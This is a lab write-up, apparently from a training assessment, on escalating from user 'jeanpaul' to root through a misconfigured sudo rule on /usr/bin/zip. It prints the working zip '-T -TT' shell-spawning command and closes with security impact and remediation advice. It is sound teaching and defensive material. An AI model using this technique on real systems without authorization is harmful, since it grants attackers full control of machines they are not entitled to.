# 04 – Linux Privilege Escalation

## 1. Objective

After obtaining SSH access as `jeanpaul`, the next objective was to enumerate the user's permissions and identify potential privilege escalation opportunities.

## 2. Sudo Permission Enumeration

I used the following command to inspect the sudo permissions assigned to the current user:

```bash
sudo -l
```

### Finding

The output revealed that `jeanpaul` was permitted to execute:

```text
/usr/bin/zip
```

with elevated privileges.

This presented a potential privilege escalation vector.

## 3. ZIP Binary Abuse

I investigated the ZIP utility as a possible privilege escalation method.

The technique uses the ZIP testing functionality to execute a custom command.

### Commands Used

First, I created a temporary filename:

```bash
TF=$(mktemp -u)
```

I then executed:

```bash
sudo zip $TF /etc/hosts -T -TT 'sh #'
```

### Explanation

| Component | Purpose |
|---|---|
| `sudo` | Executes the command with elevated privileges |
| `zip` | ZIP archive utility |
| `$TF` | Temporary archive filename |
| `/etc/hosts` | File included in the archive |
| `-T` | Tests the archive |
| `-TT` | Specifies the test command |
| `sh #` | Invokes a shell |

The command leveraged the ZIP utility's ability to execute a custom test command.

## 4. Root Access Verification

The technique successfully spawned a root shell.

I verified the resulting privileges using:

```bash
whoami
```

### Output

```text
root
```

This confirmed that privilege escalation was successful.

I also used:

```bash
id
```

to inspect the current user and group information.

## 5. Final Flag Retrieval

After confirming root access, I navigated to the root directory:

```bash
cd /root
```

The final lab flag was located in this directory.

The flag itself is not included in this public documentation.

## 6. Security Impact

The ability to execute the ZIP binary with elevated privileges allowed a lower-privileged user to obtain root-level access.

This demonstrated the security risks associated with overly permissive sudo configurations.

## 7. Recommended Remediation

- Review sudo permissions and follow the principle of least privilege.
- Remove unnecessary elevated permissions from the ZIP utility.
- Audit sudo configurations regularly.
- Restrict access to privileged command execution.
- Monitor suspicious use of utilities capable of executing external commands.

## 8. Conclusion

Privilege escalation was successfully achieved through the misconfigured sudo permission assigned to `/usr/bin/zip`.

Root access was verified, and the final lab flag was retrieved from `/root`.

This completed the privilege escalation portion of the assessment.

## Evidence

Supporting screenshots should include:

- Sudo permission enumeration.
- ZIP privilege escalation command.
- Root shell verification.
- Final flag location (with the flag redacted).
